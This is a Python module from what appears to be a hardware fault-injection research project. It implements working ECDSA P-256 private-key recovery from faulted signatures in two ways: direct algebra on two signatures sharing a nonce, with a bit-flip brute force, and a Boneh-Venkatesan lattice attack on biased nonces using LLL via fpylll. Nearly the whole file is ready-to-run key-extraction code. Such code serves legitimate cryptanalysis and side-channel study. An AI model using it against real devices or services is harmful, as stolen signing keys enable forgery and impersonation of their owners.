"""
attacks/ecdsa_fault.py

ECDSA P-256 fault/nonce key recovery. Two independent methods, both
documented, both cited:

1. recover_d_same_r(): a direct (non-lattice) recovery for the case where
   a fault corrupts the message-digest `h` (or some other additive
   constant) used internally while computing s = k^-1(h + r*d) mod n,
   AFTER the nonce k (and hence r, the x-coordinate of k*G) was already
   finalized -- so the released faulty signature shares its `r` with a
   legitimate signature of the same message. Given both signatures, the
   true k and then d are solved directly. This is the same root cause
   (same-nonce-value fault) as the classical DSA/ECDSA fault attacks
   surveyed in:
       David Naccache, Phong Q. Nguyen, Michael Tunstall, Claire Whelan,
       "Experimenting with Faults, Lattices and the DSA", PKC 2005,
       LNCS 3386, pp. 16-28.
   (That paper's main experiment is the biased-nonce lattice attack
   implemented below as method 2; this module's method 1 is the simpler,
   non-lattice special case of the same underlying nonce-value leak, used
   here because it is what the real fault campaign (Task C) can actually
   produce -- see docs/notes/phase2_taskD_summary.md.)

2. recover_d_lattice_biased_nonce(): the paper's actual method -- a
   targeted fault forces the top L bits of each per-signature nonce k_i to
   zero (so each k_i < 2**(bitlen-L)), and with m >= ~25-30 such biased
   signatures under the SAME private key, a Hidden-Number-Problem lattice
   (Boneh-Venkatesan), reduced with LLL via fpylll, recovers d exactly.
   `python3-fpylll` (WSL/Ubuntu apt package) is required for this method
   only; recover_d_same_r() has no such dependency.
"""
try:
    from fpylll import IntegerMatrix, LLL
    HAVE_FPYLLL = True
except ImportError:
    HAVE_FPYLLL = False

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import p256  # noqa: E402

N = p256.N


def recover_d_same_r(r, h_true, s_true, h_faulty, s_faulty, Q, n=N):
    """r is the (identical) nonce-derived component shared by both
    signatures. Returns the recovered private key d, or None if the two
    equations are degenerate (h_true == h_faulty) or the recovered
    candidate does not reproduce the public key Q (reported, not hidden)."""
    if h_true == h_faulty:
        return None
    # s_true*k = h_true + r*d ; s_faulty*k = h_faulty + r*d  (mod n)
    # => (s_true - s_faulty)*k = h_true - h_faulty (mod n)
    # => k = (h_true - h_faulty) * (s_true - s_faulty)^-1 (mod n)
    try:
        k = ((h_true - h_faulty) * pow((s_true - s_faulty) % n, -1, n)) % n
    except ValueError:
        return None
    # d = (s_true*k - h_true) * r^-1 mod n
    try:
        d = ((s_true * k - h_true) * pow(r, -1, n)) % n
    except ValueError:
        return None
    if p256.scalar_mult(d, p256.G) != Q:
        return None
    return d


def recover_d_same_r_bruteforce_bitflip(r, h_true, s_true, s_faulty, Q, n=N, hash_bits=256):
    """Same precondition as recover_d_same_r, but for the case where we do
    not know h_faulty directly and must brute-force it as a single-bit
    flip of h_true (consistent with this project's single-bit SEU fault
    model). Returns (d, flipped_bit) or None."""
    for bit in range(hash_bits):
        h_faulty = h_true ^ (1 << bit)
        d = recover_d_same_r(r, h_true, s_true, h_faulty, s_faulty, Q, n)
        if d is not None:
            return (d, bit)
    return None


def recover_d_lattice_biased_nonce(sig_list, bias_bits, Q, n=N, embed_weight=1):
    """sig_list: list of (r_i, s_i, h_i) tuples, all under the SAME private
    key d, each produced with a nonce k_i whose TOP `bias_bits` bits are
    known to be zero (k_i < 2**(bitlen-bias_bits)), per Naccache, Nguyen,
    Tunstall, Whelan (PKC 2005) / the Boneh-Venkatesan Hidden Number
    Problem lattice embedding.

    Construction (dimension m+2, a from-scratch implementation of the
    standard HNP/Kannan embedding, not copied from any third-party
    package): with a_i = h_i*s_i^-1 mod n, b_i = r_i*s_i^-1 mod n,
        row_i  (i=0..m-1): n * e_i                         (mod-n freedom)
        row_m             : (b_0,...,b_{m-1}, 1, 0)         (coefficient = d)
        row_{m+1}         : (a_0,...,a_{m-1}, 0, embed_weight)  (offset, forced
                                                                  coefficient 1)
    The integer combination  d*row_m + 1*row_{m+1} - sum(c_i*row_i)  equals
    (k_0,...,k_{m-1}, d, embed_weight), whose first m coordinates are all
    bounded by B = 2**(bitlen-bias_bits); with enough signatures this is
    (one of) the shortest vectors in the lattice, so LLL surfaces it.
    Every row of the LLL-reduced basis is checked by deriving a candidate
    private key from its d-column and comparing against the real public
    key Q (p256.scalar_mult), so this function does not report a false
    "recovery" if LLL happens not to find the right vector -- it returns
    None in that case, honestly, rather than guessing.

    Requires fpylll (`sudo apt install -y python3-fpylll` in WSL)."""
    if not HAVE_FPYLLL:
        raise RuntimeError("fpylll is required for recover_d_lattice_biased_nonce "
                            "(sudo apt install -y python3-fpylll in WSL)")
    m = len(sig_list)
    bitlen = n.bit_length()
    B = 2 ** (bitlen - bias_bits)
    # The m "small" coordinates (each bounded by B) must be scaled up to
    # the same order of magnitude as the (unscaled, full-size ~n) private
    # key coordinate for LLL to treat them comparably; otherwise the
    # private-key coordinate dominates the vector's norm regardless of how
    # biased the nonces are, and LLL never surfaces the intended vector.
    C = max(1, n // B)

    a = []  # a_i = h_i * s_i^-1 mod n
    b = []  # b_i = r_i * s_i^-1 mod n
    for (r_i, s_i, h_i) in sig_list:
        s_inv = pow(s_i, -1, n)
        a.append((h_i * s_inv) % n)
        b.append((r_i * s_inv) % n)

    dim = m + 2
    M = IntegerMatrix(dim, dim)
    for i in range(m):
        M[i, i] = n * C
    for j in range(m):
        M[m, j] = (C * b[j]) % (n * C)
    M[m, m] = 1
    for j in range(m):
        M[m + 1, j] = (C * a[j]) % (n * C)
    M[m + 1, m + 1] = embed_weight

    LLL.reduction(M)

    for i in range(dim):
        d_candidate = M[i, m] % n
        for sign in (1, -1):
            d_try = (sign * d_candidate) % n
            if d_try != 0 and p256.scalar_mult(d_try, p256.G) == Q:
                return d_try
    return None


if __name__ == "__main__":
    print("attacks/ecdsa_fault.py: module import OK; fpylll available:", HAVE_FPYLLL)
